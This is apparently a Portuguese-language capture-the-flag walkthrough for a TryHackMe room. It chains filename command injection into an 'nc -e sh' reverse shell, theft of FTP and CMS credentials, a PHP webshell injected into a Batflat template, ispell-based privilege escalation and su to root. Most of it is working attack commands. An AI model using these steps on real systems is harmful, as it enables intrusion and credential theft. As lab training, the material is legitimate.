# Tempus Fugit Durius

Sala: [Tempus Fugit Durius](https://tryhackme.com/room/tempusfugitdurius) · Categoria: Challenge · Dificuldade: Hard

## Preparação: do upload ao host interno

Inicie a **Lab Machine** e conecte sua Kali à VPN. A AttackBox não é necessária. Defina o IP temporário exibido na sala e examine os serviços:

```bash
IP='<IP_DA_LAB_MACHINE>'
nmap -Pn -sT -sV -p22,80,111 "$IP"
curl -fsS "http://$IP/upload" | grep -E 'form|type="file"'
```

O formulário aceita arquivos `.txt` e `.rtf`. O nome enviado é concatenado a um comando `cat` sem escapar metacaracteres de shell. Confirme a execução com o [auxiliar de upload](scripts/tempus_upload.py):

```bash
python3 scripts/tempus_upload.py "$IP" id
python3 scripts/tempus_upload.py "$IP" 'cat m*'
```

O primeiro teste deve mostrar `uid=1000(www)`. O segundo lê `main.py` no diretório atual do contêiner; anote o usuário e a senha passados a `ftp.login(...)`. A aplicação limita o nome do arquivo a 30 caracteres. Por isso, `cat m*` funciona aqui, enquanto um caminho longo ou outro ponto após `.txt` pode falhar na validação da extensão.

Para operar a rede interna, abra uma shell reversa curta. Converta **o IP da sua VPN** à forma hexadecimal de IPv4; mantenha uma porta de quatro dígitos para respeitar os 30 caracteres do nome:

```bash
VPN_IP='<IP_DA_SUA_VPN>'
VPN_HEX=$(python3 -c 'import ipaddress,sys; print("0x%08X" % int(ipaddress.ip_address(sys.argv[1])))' "$VPN_IP")
printf '%s' "a.txt;nc $VPN_HEX 9001 -e sh" | wc -c
```

Se a VPN estiver na Kali, escute com `nc -lvnp 9001`. Se a Kali usar a VPN do Windows, execute no Windows o [listener PowerShell](scripts/tempus_listener.ps1) vinculado ao IP da VPN:

```powershell
.\scripts\tempus_listener.ps1 -BindAddress '<IP_DA_VPN>' -Port 9001
```

Em outro terminal, dispare o upload:

```bash
python3 scripts/tempus_upload.py "$IP" "nc $VPN_HEX 9001 -e sh"
```

A chamada HTTP pode expirar enquanto a shell está aberta; confirme a conexão pelo listener. No contêiner, verifique `id`, `ip route`, `getent hosts ftp.mofo.pwn newcms.mofo.pwn` e `cat main.py`. O host interno do CMS aparece como `newcms.mofo.pwn`. Recupere `creds.txt` do FTP com as credenciais vistas em `main.py`:

```bash
python3 -c "from ftplib import FTP; f=FTP('ftp.mofo.pwn'); f.login('<USUARIO_FTP>','<SENHA_FTP>'); f.retrbinary('RETR creds.txt',lambda b: print(b.decode()))"
```

O arquivo entrega o usuário e a senha do painel Batflat. Para usar o [auxiliar do CMS](scripts/tempus_cms.py) dentro do contêiner, envie-o pelo mesmo formulário a que você já tem acesso. O upload normal o replica no FTP interno:

```bash
curl -sS -F 'file=@scripts/tempus_cms.py;filename=cms.txt' "http://$IP/upload" -o /dev/null
```

Na shell do contêiner, baixe o script do FTP e entre no painel. Substitua as credenciais obtidas no próprio laboratório:

```bash
python3 -c "from ftplib import FTP; f=FTP('ftp.mofo.pwn'); f.login('<USUARIO_FTP>','<SENHA_FTP>'); f.retrbinary('RETR cms.txt',open('/tmp/cms.py','wb').write)"
CMS_PASS='<SENHA_ADMIN_DO_CREDS_TXT>' python3 /tmp/cms.py login
```

O login mostra links com `t=<TOKEN_DA_SESSAO>`. Na área de temas, selecione **batblog**, localize a opção `/themes/batblog/blog.html` e copie o caminho da URL correspondente. O auxiliar lê o conteúdo atual, acrescenta um pequeno trecho PHP de diagnóstico e salva o template:

```bash
TOKEN='<TOKEN_DA_SESSAO>'
python3 /tmp/cms.py get "/admin/settings/theme/batblog?t=$TOKEN"
python3 /tmp/cms.py inject "/admin/settings/theme/batblog/<HASH_DE_BLOG_HTML>?t=$TOKEN"
python3 /tmp/cms.py get "/admin/settings/theme/batblog/activate?t=$TOKEN"
python3 /tmp/cms.py shell id
```

O último comando deve mostrar `uid=33(www-data)`: agora a execução é no **host** do CMS, não no contêiner Flask. O hash do arquivo e o token vêm da sua instância; não os adivinhe. Se a ativação já estiver marcada, apenas confirme que `/blog?cmd=id` mostra `www-data`.

## Pergunta 1 - What is flag 1?

No host, confirme que `ispell` tem o bit SGID do grupo `adm` e que o log de autenticação pertence a esse grupo:

```bash
python3 /tmp/cms.py shell 'ls -l /usr/bin/ispell /var/log/auth.log'
```

O escape `!` de `ispell` executa comandos com o grupo efetivo `adm`. Crie uma palavra inexistente para abrir o corretor, forneça a sequência após um breve atraso para o prompt ficar pronto e copie o log para um arquivo legível pelo usuário `www-data`:

```bash
python3 /tmp/cms.py shell 'printf "xxyyzz\n" >/tmp/word'
python3 /tmp/cms.py shell '(sleep 1; printf "!cp /var/log/auth.log /tmp/auth.txt\n"; sleep 1; printf "q\n") | timeout 6 script -q -c "stty rows 24 cols 80; TERM=xterm ispell /tmp/word" /dev/null >/tmp/ispell.out; ls -l /tmp/auth.txt'
python3 /tmp/cms.py shell "grep -i 'invalid user' /tmp/auth.txt | tail -6"
```

No log, procure uma tentativa de SSH em que uma string com formato de senha foi inserida no lugar do nome de usuário. Confirme esse candidato com `su` **somente na VM da sala**. O comando abaixo escreve uma ação curta para ser executada por root e usa `script` para oferecer um terminal ao `su`:

```bash
python3 /tmp/cms.py shell 'printf "cat /home/benclower/flag1.txt\n" >/tmp/rootcmd.sh; chmod +x /tmp/rootcmd.sh'
python3 /tmp/cms.py shell '(sleep 1; printf "<SENHA_ENCONTRADA_NO_LOG>\n") | timeout 6 script -q -c "su root -c /tmp/rootcmd.sh" /dev/null | tail -c 300'
```

Leia a primeira flag no arquivo da conta `benclower` e envie-a à pergunta 1.

Resposta: `THM{Nic...}`

## Pergunta 2 - What is flag 2?

Depois de confirmar a senha de root, substitua o conteúdo do comando temporário para ler o segundo arquivo e execute novamente o mesmo `su`:

```bash
python3 /tmp/cms.py shell 'printf "cat /root/flag2.txt\n" >/tmp/rootcmd.sh; chmod +x /tmp/rootcmd.sh'
python3 /tmp/cms.py shell '(sleep 1; printf "<SENHA_ENCONTRADA_NO_LOG>\n") | timeout 6 script -q -c "su root -c /tmp/rootcmd.sh" /dev/null | tail -c 300'
```

Envie a segunda flag à pergunta 2 e confirme os 100% da sala. Encerre a Lab Machine após a validação.

Resposta: `THM{Gre...}`

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [tempus_upload.py](scripts/tempus_upload.py) | Monta o upload com o nome injetado e mostra o retorno do servidor. |
| [tempus_listener.ps1](scripts/tempus_listener.ps1) | Recebe a shell reversa no IP da VPN do Windows, quando a Kali usa essa VPN. |
| [tempus_cms.py](scripts/tempus_cms.py) | Mantém a sessão Batflat, enumera o editor, altera `blog.html` e executa comandos de diagnóstico no host. |
